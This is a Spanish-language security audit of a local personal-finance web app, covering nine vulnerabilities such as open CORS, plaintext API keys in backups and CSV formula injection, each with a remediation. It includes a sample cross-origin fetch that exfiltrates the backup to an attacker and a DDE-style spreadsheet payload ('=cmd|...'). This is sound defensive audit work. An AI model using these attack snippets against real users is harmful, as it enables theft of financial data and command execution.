# 🛡️ Auditoría de Seguridad y Análisis de Riesgos
**Proyecto:** Control Financiero Inteligente (AntiGravity)  
**Fecha:** 22 de Septiembre de 2026  
**Tipo de Evaluación:** Revisión de Arquitectura, Modelado de Amenazas y Análisis Estático de Código Fuente  
**Estado:** Documento de Diagnóstico y Plan de Remediación

---

## 📋 Resumen Ejecutivo

La aplicación es un gestor financiero personal moderno y funcional desarrollado con **React (Vite)** en el frontend y **Node.js (Express + SQLite)** en el backend. 

Al tratarse de una herramienta que gestiona **información financiera sensible** (ingresos, sueldos, deudas de tarjetas de crédito, gastos diarios y comprobantes bancarios), así como **credenciales de terceros** (Google Gemini API Key), su superficie de ataque debe analizarse con rigor. 

El presente informe detalla **9 vectores de riesgo y vulnerabilidades identificadas**, clasificadas según el estándar internacional **OWASP Top 10** y **CWE (Common Weakness Enumeration)**, acompañadas de sus propuestas técnicas de solución inmediata y preventiva.

---

## 🚦 Matriz de Severidad de Riesgos

| ID | Vulnerabilidad / Riesgo | Severidad | OWASP / CWE | Área Afectada |
| :--- | :--- | :---: | :---: | :--- |
| **SEC-01** | CORS Totalmente Abierto y Riesgo Crítico de Exfiltración Cross-Origin | **CRÍTICA** | OWASP A01 / CWE-942 | `server/index.js` |
| **SEC-02** | Exposición de la API Key en Texto Plano en Copias de Seguridad | **ALTA** | OWASP A02 / CWE-312 | `server/routes/settings.js` |
| **SEC-03** | Ausencia Total de Autenticación y Control de Acceso Local | **ALTA** | OWASP A01 / CWE-306 | Todas las rutas `/api/*` |
| **SEC-04** | Exposición de la Aplicación en Red Local Abierta (`0.0.0.0`) | **ALTA** | OWASP A05 / CWE-1327 | `server/index.js` |
| **SEC-05** | Operación de Restauración Destructiva sin Confirmación ni Respaldo Previo | **MEDIA** | OWASP A04 / CWE-284 | `server/routes/settings.js` |
| **SEC-06** | Subida de Archivos con Validación Débil y Potencial XSS Almacenado | **MEDIA** | OWASP A04 / CWE-434 | `server/routes/ai.js` |
| **SEC-07** | Inyección de Fórmulas en la Exportación a CSV (Formula Injection) | **MEDIA** | OWASP A03 / CWE-1236 | `TransactionsView.jsx` |
| **SEC-08** | Falta de Cabeceras HTTP de Seguridad (Helmet) y Límites de Tasa (Rate Limiting) | **BAJA** | OWASP A05 / CWE-693 | `server/index.js` |
| **SEC-09** | Fuga de Información del Sistema en Respuestas de Error (500) | **BAJA** | OWASP A05 / CWE-209 | Todos los controladores |

---

## 🔍 Análisis Detallado de Vulnerabilidades y Propuestas de Solución

---

### SEC-01: CORS Totalmente Abierto y Riesgo de Exfiltración Cross-Origin
* **Severidad:** 🔴 **CRÍTICA**
* **Ubicación:** `server/index.js` (Línea 29: `app.use(cors())`)
* **Categoría:** OWASP A01:2021 – Broken Access Control / CWE-942

#### ⚠️ El Peligro
Actualmente, el backend ejecuta `cors()` sin ningún tipo de configuración de orígenes permitidos. Esto provoca que el servidor envíe el encabezado:
```http
Access-Control-Allow-Origin: *
```
Dado que la aplicación corre en un puerto local (`http://localhost:3001`), **cualquier página web que el usuario visite en su navegador habitual** (un blog, un foro, un sitio con anuncios infectados) puede ejecutar código JavaScript silencioso en segundo plano hacia `http://localhost:3001`.

#### 💥 Impacto
Un atacante remoto puede forzar al navegador del usuario a realizar peticiones como:
```javascript
fetch('http://localhost:3001/api/settings/backup')
  .then(res => res.json())
  .then(data => enviarAServidorAtacante(data));
```
Sin que el usuario lo note, un sitio web externo puede **robar todo el historial financiero**, las deudas de tarjetas, los salarios y la clave de Gemini, o incluso enviar un `POST /api/settings/restore` para vaciar la base de datos.

#### 💡 Solución Propuesta
1. Restringir CORS estrictamente al origen del frontend de desarrollo y producción local (ej: `http://localhost:5173` y `http://localhost:3001`).
2. Rechazar peticiones de orígenes desconocidos (`Origin: https://sitio-malicioso.com`):
```javascript
const allowedOrigins = ['http://localhost:5173', 'http://localhost:3001', 'http://127.0.0.1:3001'];
app.use(cors({
  origin: (origin, callback) => {
    // Permitir peticiones sin origen (como apps locales, scripts o cURL) o las permitidas
    if (!origin || allowedOrigins.includes(origin)) {
      return callback(null, true);
    }
    return callback(new Error('Bloqueado por política de CORS'));
  }
}));
```

---

### SEC-02: Exposición de la API Key en Texto Plano en Copias de Seguridad
* **Severidad:** 🟠 **ALTA**
* **Ubicación:** `server/routes/settings.js` (Líneas 55-80: endpoint `GET /backup`)
* **Categoría:** OWASP A02:2021 – Cryptographic Failures / CWE-312

#### ⚠️ El Peligro
En `GET /api/settings`, la aplicación tiene la buena práctica de enmascarar la API Key (`••••••••1234`). Sin embargo, en el endpoint de descarga de copia de seguridad:
```javascript
const settings = db.prepare('SELECT * FROM settings').all();
```
Se extraen todas las filas de la tabla `settings` y se exportan **en texto plano sin filtrar ni cifrar** dentro del archivo `finanzas_backup_YYYY-MM-DD.json`.

#### 💥 Impacto
Si el usuario descarga su copia de seguridad y la guarda en un servicio en la nube (Google Drive, OneDrive), un pendrive o accidentalmente la comparte/sube a un repositorio de GitHub, su clave privada de Google AI Studio / Gemini queda completamente expuesta a fugas o uso abusivo de su cuota.

#### 💡 Solución Propuesta
1. **Exclusión o limpieza de secretos en la exportación:** Antes de generar el JSON de respaldo, eliminar o vaciar el valor de `gemini_api_key`, o pedir explícitamente al usuario una confirmación si desea incluir credenciales.
2. **Cifrado opcional con contraseña:** Proporcionar la opción de cifrar el archivo de backup mediante AES-256-GCM con una contraseña ingresada por el usuario al momento de exportar.

---

### SEC-03: Ausencia Total de Autenticación y Control de Acceso Local
* **Severidad:** 🟠 **ALTA**
* **Ubicación:** Todo el backend (`server/routes/*`)
* **Categoría:** OWASP A01:2021 – Broken Access Control / CWE-306

#### ⚠️ El Peligro
No existe ningún mecanismo de autenticación (sesiones, contraseñas, PIN ni tokens JWT). Cualquier cliente HTTP que envíe una petición a cualquier endpoint (`/api/transactions`, `/api/fixed-expenses`, etc.) es aceptado inmediatamente sin verificación de identidad.

#### 💥 Impacto
Cualquier otro usuario o aplicación que comparta la máquina o la red puede realizar operaciones de lectura, modificación y borrado indiscriminado de información privada.

#### 💡 Solución Propuesta
Para una aplicación de escritorio o uso personal local:
1. Implementar un **PIN maestro o contraseña local** almacenada mediante hash robusto (`bcrypt` o `argon2`).
2. Generar una cookie de sesión `HttpOnly` y `SameSite=Strict` o un token de sesión temporal tras validar el PIN.
3. Crear un middleware simple `requireAuth` que verifique la sesión antes de procesar cualquier llamada a la API.

---

### SEC-04: Exposición de la Aplicación en Red Local Abierta (`0.0.0.0`)
* **Severidad:** 🟠 **ALTA**
* **Ubicación:** `server/index.js` (Línea 67: `app.listen(PORT, ...)`)
* **Categoría:** OWASP A05:2021 – Security Misconfiguration / CWE-1327

#### ⚠️ El Peligro
La llamada `app.listen(PORT, () => ...)` sin especificar la dirección de enlace (`host`) hace que Express escuche en `0.0.0.0`. Esto significa que el servidor responde peticiones provenientes de **cualquier interfaz de red** (tarjeta Ethernet, adaptador Wi-Fi, etc.).

#### 💥 Impacto
Si el usuario conecta su computadora a una red Wi-Fi compartida (oficina, universidad, cafetería, aeropuerto) o a la red del hogar con visitas:
* Cualquier dispositivo en la misma red local puede ingresar a `http://<IP_LOCAL>:3001` desde su propio navegador y ver o manipular todas las finanzas, sin necesidad de autorización.

#### 💡 Solución Propuesta
Vincular el servidor explícitamente a `127.0.0.1` (localhost exclusivo de la máquina):
```javascript
const HOST = '127.0.0.1';
app.listen(PORT, HOST, () => {
  console.log(`Backend server corriendo exclusivamente en local: http://${HOST}:${PORT}`);
});
```
*(Si en el futuro se deseara permitir el acceso desde el teléfono en la misma casa, se debe habilitar junto con autenticación por PIN/contraseña).*

---

### SEC-05: Operación de Restauración Destructiva sin Confirmación ni Respaldo Previo
* **Severidad:** 🟡 **MEDIA**
* **Ubicación:** `server/routes/settings.js` (Líneas 119-127: `POST /api/settings/restore`)
* **Categoría:** OWASP A04:2021 – Insecure Design / CWE-284

#### ⚠️ El Peligro
El endpoint de restauración ejecuta un vaciado masivo e incondicional:
```sql
DELETE FROM fixed_expense_payments;
DELETE FROM fixed_expense_versions;
DELETE FROM fixed_expenses;
DELETE FROM transactions;
DELETE FROM subdivisions;
DELETE FROM categories;
```
Si el usuario sube un archivo JSON corrupto, incompleto o erróneo, o si se interrumpe la carga:
1. No se realiza una copia de seguridad automática de seguridad previa.
2. Aunque la operación corre en una transacción, una estructura parcialmente válida pero con datos incompletos sustituirá permanentemente la base de datos real.

#### 💥 Impacto
Pérdida irreversible de meses o años de registros financieros por un simple error humano o fallo en la carga del archivo.

#### 💡 Solución Propuesta
1. **Auto-backup antes de restaurar:** Antes de ejecutar los `DELETE`, crear una copia física de seguridad en `data/backups/auto_pre_restore_TIMESTAMP.db`.
2. **Validación estricta de esquema antes de tocar la BDD:** Validar con un esquema (ej. Zod o verificación de tipos estricta) la integridad del JSON antes de abrir la transacción de base de datos.

---

### SEC-06: Subida de Archivos con Validación Débil y Potencial XSS Almacenado
* **Severidad:** 🟡 **MEDIA**
* **Ubicación:** `server/routes/ai.js` (Líneas 17 y 26-32) y `server/index.js` (Línea 38)
* **Categoría:** OWASP A04:2021 – Insecure Design / CWE-434

#### ⚠️ El Peligro
1. **Confianza en el MIME Type del cliente:** `file.mimetype` es enviado por la cabecera HTTP del cliente y puede ser falsificado fácilmente.
2. **Preservación de la extensión original:** `const ext = path.extname(file.originalname) || '.png';`. Si un usuario o atacante envía un archivo con nombre `factura.html` o `comprobante.svg` pero declara `Content-Type: image/png`, el archivo se guarda en el servidor como `.html` o `.svg`.
3. **Servicio estático sin protección:** `app.use('/uploads', express.static(uploadsDir))` sirve los archivos de forma directa. Si alguien accede a la URL del comprobante `.html` o `.svg`, el navegador puede interpretar código `<script>` embebido en el contexto del origen (XSS Almacenado).
4. **Endpoint Base64 síncrono:** En `/api/ai/parse-base64`, se usa `fs.writeFileSync` síncrono con un buffer de hasta 25 MB, lo cual bloquea el Event Loop de Node.js durante la escritura.

#### 💡 Solución Propuesta
1. **Forzar extensiones seguras según el tipo real:** No confiar en `file.originalname`. Mapear extensiones estrictas a una lista blanca (`.jpg`, `.jpeg`, `.png`, `.webp`, `.pdf`).
2. **Validación de Magic Bytes:** Comprobar la firma binaria de los primeros bytes del archivo (usando librerías como `file-type` o comprobaciones de buffer) para asegurar que un archivo `.png` sea verdaderamente una imagen.
3. **Cabecera de aislamiento para estáticos:** Configurar `express.static` para forzar descarga o impedir ejecución de scripts:
```javascript
app.use('/uploads', express.static(uploadsDir, {
  setHeaders: (res, filePath) => {
    res.setHeader('Content-Security-Policy', "default-src 'none'");
    res.setHeader('X-Content-Type-Options', 'nosniff');
  }
}));
```
4. Reemplazar `fs.writeFileSync` por `await fs.promises.writeFile`.

---

### SEC-07: Inyección de Fórmulas en la Exportación a CSV (Formula Injection)
* **Severidad:** 🟡 **MEDIA**
* **Ubicación:** `client/src/components/TransactionsView.jsx` (Líneas 80-109: `handleExportCSV`)
* **Categoría:** OWASP A03:2021 – Injection / CWE-1236

#### ⚠️ El Peligro
La exportación a CSV toma campos de texto libre como `description` y los coloca dentro del archivo:
```javascript
`"${(t.description || '').replace(/"/g, '""')}"`
```
Si una transacción (ingresada a mano o extraída de un ticket con OCR) contiene texto que comienza con los caracteres especiales `=`, `+`, `-`, `@`, `\t` o `\r` (por ejemplo: `=SUM(...)` o `=cmd|' /C ...'!A0`):
* Cuando el usuario descarga el CSV y lo abre en Microsoft Excel, Google Sheets o LibreOffice Calc, el programa de planilla de cálculo interpreta el texto como una **fórmula ejecutable**.

#### 💥 Impacto
Posible ejecución de macros no deseadas, congelamiento del programa de hojas de cálculo o llamadas a URLs externas a través de funciones como `=HYPERLINK()`.

#### 💡 Solución Propuesta
Sanitizar cualquier celda que comience con caracteres de comando agregando una comilla simple (`'`) al principio para forzar a Excel a tratarlo como texto plano:
```javascript
function sanitizeCsvCell(value) {
  if (!value) return '""';
  const str = String(value).trim();
  const dangerousChars = ['=', '+', '-', '@', '\t', '\r'];
  if (dangerousChars.some(char => str.startsWith(char))) {
    return `"'${str.replace(/"/g, '""')}"`;
  }
  return `"${str.replace(/"/g, '""')}"`;
}
```

---

### SEC-08: Falta de Cabeceras de Seguridad HTTP y Protección Contra DoS
* **Severidad:** 🟢 **BAJA**
* **Ubicación:** `server/index.js`
* **Categoría:** OWASP A05:2021 – Security Misconfiguration / CWE-693

#### ⚠️ El Peligro
1. No se utiliza el middleware estándar `helmet`. La aplicación no envía cabeceras como `X-Frame-Options`, `X-Content-Type-Options`, `Strict-Transport-Security` ni `Content-Security-Policy`.
2. El tamaño máximo de cuerpo permitido es `25mb` de forma global:
   ```javascript
   app.use(express.json({ limit: '25mb' }));
   ```
3. No hay un límite de peticiones por minuto (`rate-limiting`).

#### 💡 Solución Propuesta
1. Instalar y configurar `helmet`:
   ```javascript
   import helmet from 'helmet';
   app.use(helmet({ contentSecurityPolicy: false })); // Ajustado para desarrollo/producción SPA
   ```
2. Limitar el límite de 25 MB exclusivamente a las rutas de subida de imágenes (`/api/ai/*`) y mantener el estándar de `1mb` para las rutas CRUD habituales.
3. Agregar `express-rate-limit` para prevenir sobrecarga de la API.

---

### SEC-09: Fuga de Información del Sistema en Respuestas de Error
* **Severidad:** 🟢 **BAJA**
* **Ubicación:** Rutas del backend (`catch (err) { res.status(500).json({ error: err.message }); }`)
* **Categoría:** OWASP A05:2021 – Security Misconfiguration / CWE-209

#### ⚠️ El Peligro
Cuando ocurre una excepción en Node.js o SQLite, el mensaje crudo (`err.message`) se devuelve directamente al cliente. Esto puede revelar rutas absolutas de carpetas (`C:\Users\teenc\...`), nombres de tablas o columnas de la base de datos, o detalles del motor de Node.js.

#### 💡 Solución Propuesta
1. En producción, devolver un mensaje genérico al usuario (`"Ocurrió un error interno en el servidor"`) y registrar los detalles completos únicamente en la consola del servidor (`console.error`).

---

## 🗺️ Plan de Implementación Recomendado (Roadmap de Remediación)

Para solucionar estas vulnerabilidades de forma ordenada y sin romper la funcionalidad actual de la aplicación, se recomienda seguir estas 3 fases:

### Fase 1: Inmediata y Crítica (Esfuerzo: Bajo | Impacto: Máximo)
- [ ] **SEC-04**: Restringir el bind del servidor a `127.0.0.1` en `server/index.js`.
- [ ] **SEC-01**: Configurar CORS para permitir únicamente los orígenes locales del proyecto (`http://localhost:5173` y `http://localhost:3001`).
- [ ] **SEC-02**: Enmascarar u omitir `gemini_api_key` en la exportación de backups JSON.

### Fase 2: Robustez de Datos y Archivos (Esfuerzo: Medio | Impacto: Alto)
- [ ] **SEC-05**: Implementar backup automático antes de ejecutar la restauración en `/api/settings/restore`.
- [ ] **SEC-06**: Forzar lista blanca estricta de extensiones en `multer` y configurar cabeceras seguras en `/uploads`.
- [ ] **SEC-07**: Sanitizar celdas en la exportación CSV (`sanitizeCsvCell`).

### Fase 3: Seguridad Perimetral y Control de Acceso (Esfuerzo: Medio | Impacto: Moderado)
- [ ] **SEC-08**: Incorporar `helmet` y ajustar los límites de tamaño en `express.json()`.
- [ ] **SEC-03**: Evaluar la adición de un PIN maestro de inicio de sesión si la computadora es de uso compartido.
- [ ] **SEC-09**: Unificar el middleware de manejo de errores para ocultar mensajes internos de SQLite en producción.
